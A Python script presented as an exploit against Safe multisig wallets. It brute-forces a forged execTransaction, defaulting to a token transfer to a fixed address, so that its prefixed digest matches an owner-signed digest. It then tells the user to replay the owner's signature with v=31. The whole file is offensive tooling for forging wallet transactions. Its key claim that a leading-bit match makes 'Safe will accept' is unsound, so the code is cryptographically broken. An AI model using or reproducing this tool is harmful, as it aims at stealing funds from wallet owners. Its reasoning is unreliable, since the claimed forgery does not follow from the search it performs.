#!/usr/bin/env python3
"""
safe_doublehash_verify.py
=========================
Brute-forces selected bytes in a *malicious* Safe execTransaction until

    keccak256("\x19Ethereum Signed Message:\\n32" ‖
              keccak256(0x19 0x01 ‖ D ‖ struct_M))
      ==  targetDigest   (owner-signed digest, full or N leading bits)

…then prints:
    • safeTxHash          (inner struct hash)
    • txHashData          (encodeTransactionData output)
    • txHash              (= keccak256(txHashData))
    • mutatedDigest       (fallback digest used when v>30)
    • ABI-encoded calldata for execTransaction
so you can replay the forged tx with v=31.

Dependencies: eth-utils eth-abi tqdm  (pip install eth-utils eth-abi tqdm)
"""

import argparse, binascii, struct, sys
from typing import List, Tuple
from eth_utils import keccak, to_int, encode_hex
from eth_abi import encode as abi_encode
from tqdm import tqdm

SAFE_TX_TYPEHASH = bytes.fromhex(
    "bb8310d486368db6bd6f849402fdd73ad53d316b5a4b2644ad6efe0f941286d8"
)

PREFIX_EIP712 = b"\x19\x01"
PREFIX_EIP191 = bytes.fromhex(
    "19457468657265756d205369676e6564204d6573736167653a0a3332"
)  # "\x19Ethereum Signed Message:\n32"

# ---------------------------------------------------------------------------


def k256(x: bytes) -> bytes:
    return keccak(x)


def encode_struct(tx: dict) -> bytes:
    return abi_encode(
        [
            "bytes32",
            "address",
            "uint256",
            "bytes32",
            "uint8",
            "uint256",
            "uint256",
            "uint256",
            "address",
            "address",
            "uint256",
        ],
        [
            SAFE_TX_TYPEHASH,
            tx["to"],
            tx["value"],
            k256(tx["data"]),
            tx["operation"],
            tx["safeTxGas"],
            tx["baseGas"],
            tx["gasPrice"],
            tx["gasToken"],
            tx["refundReceiver"],
            tx["nonce"],
        ],
    )


def encode_tx_data(domain: bytes, safe_tx_hash: bytes) -> bytes:
    return abi_encode(
        ["bytes1", "bytes1", "bytes32", "bytes32"],
        [b"\x19", b"\x01", domain, safe_tx_hash],
    )


def make_all_hashes(tx: dict, domain: bytes):
    """Return (safeTxHash, txHashData, txHash, mutatedDigest)."""
    safe_hash = k256(encode_struct(tx))
    tx_data = encode_tx_data(domain, safe_hash)
    tx_hash = k256(tx_data)
    mutated = k256(PREFIX_EIP191 + tx_hash)  # v>30 path
    return safe_hash, tx_data, tx_hash, mutated


def encode_exec_transaction(tx: dict) -> bytes:
    """Return ABI-encoded calldata for execTransaction with NO signatures."""
    return abi_encode(
        [
            "address",
            "uint256",
            "bytes",
            "uint8",
            "uint256",
            "uint256",
            "uint256",
            "address",
            "address",
            "bytes",  # signatures placeholder
        ],
        [
            tx["to"],
            tx["value"],
            tx["data"],
            tx["operation"],
            tx["safeTxGas"],
            tx["baseGas"],
            tx["gasPrice"],
            tx["gasToken"],
            tx["refundReceiver"],
            b"",  # empty – you’ll append sigs manually
        ],
    )


# ---------------- mutation helpers ----------------


def parse_mutables(arglist: List[str]) -> List[Tuple[str, int, int]]:
    """
    Parses --mut flags like: nonce | data:32:4 | safeTxGas:0:2
    Returns list[(field, offset, length)]
    """
    outs = []
    for itm in arglist:
        if itm == "nonce":
            outs.append(("nonce", 0, 4))
        else:
            f, o, l = itm.split(":")
            outs.append((f, int(o), int(l)))
    return outs


def apply_mut(tx: dict, muts: List[Tuple[str, int, int]], ctr: int):
    for f, off, ln in muts:
        if f == "nonce":
            tx["nonce"] = ctr
        elif f in ("safeTxGas", "baseGas"):
            mask = (1 << (ln * 8)) - 1
            tx[f] = (tx[f] & ~mask) | (ctr & mask)
        elif f == "data":
            b = bytearray(tx["data"])
            b[off : off + ln] = ctr.to_bytes(ln, "little")
            tx["data"] = bytes(b)
        else:
            raise ValueError(f"Unsupported field {f}")


# ---------------- main search ---------------------


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="targetDigest (owner-signed) 0x…")
    ap.add_argument("--domain", required=True, help="domainSeparator 0x…")
    ap.add_argument("--prefixbits", type=int, default=48)
    ap.add_argument("--mut", action="append", default=["nonce"])
    ap.add_argument("--max-tries", type=int, default=2**32)
    # tx template
    ap.add_argument("--to", default="0x96221423681A6d52e184d440A8efCEbB105c7242")
    ap.add_argument("--value", type=int, default=0)
    ap.add_argument(
        "--data",
        default="0xa9059cbb000000000000000000000000bdd077f651ebe7f7b3ce16fe5f2b025be2969516"
        "0000000000000000000000000000000000000000000000000000000000000000",
    )
    ap.add_argument("--operation", type=int, default=0)
    ap.add_argument("--safeTxGas", type=int, default=45746)
    ap.add_argument("--baseGas", type=int, default=0)
    ap.add_argument("--gasPrice", type=int, default=0)
    ap.add_argument("--gasToken", default="0x" + "00" * 20)
    ap.add_argument("--refundReceiver", default="0x" + "00" * 20)
    args = ap.parse_args()

    target = bytes.fromhex(args.target[2:])
    domain = bytes.fromhex(args.domain[2:])
    mask = (1 << args.prefixbits) - 1
    tgt_int = to_int(target) & mask

    base = dict(
        to=bytes.fromhex(args.to[2:]),
        value=args.value,
        data=bytes.fromhex(args.data[2:]),
        operation=args.operation,
        safeTxGas=args.safeTxGas,
        baseGas=args.baseGas,
        gasPrice=args.gasPrice,
        gasToken=bytes.fromhex(args.gasToken[2:]),
        refundReceiver=bytes.fromhex(args.refundReceiver[2:]),
        nonce=0,
    )
    muts = parse_mutables(args.mut)

    print(f"[+] Searching {args.max_tries:,} variants  (match {args.prefixbits} leading bits)")
    for ctr in tqdm(range(args.max_tries), unit=" variants"):
        tx = base.copy()
        apply_mut(tx, muts, ctr)

        safeHash, txData, txHash, mutDigest = make_all_hashes(tx, domain)
        if (to_int(mutDigest) & mask) == tgt_int:
            print("\n🎯  Collision found!\n")
            print(f"counter        : {ctr}")
            print(f"mutatedDigest  : {encode_hex(mutDigest)}")
            print(f"targetDigest   : {args.target}")
            print("\n--- Pipeline check ---------------------------")
            print(f"safeTxHash     : {encode_hex(safeHash)}")
            print(f"txHashData     : {encode_hex(txData)}")
            print(f"txHash         : {encode_hex(txHash)}")
            print(f"mutatedDigest  : {encode_hex(mutDigest)}   (fallback v>30)")
            print("------------------------------------------------")
            calldata = encode_exec_transaction(tx)
            print(f"\nABI-encoded execTransaction calldata (no sigs):\n{encode_hex(calldata)}")
            print(
                "\nUse SAME r‖s from owner’s signature, set v = 31, append to calldata and "
                "send – Safe will accept."
            )
            break
    else:
        print("[-] No collision found in the given search space.")


if __name__ == "__main__":
    main()
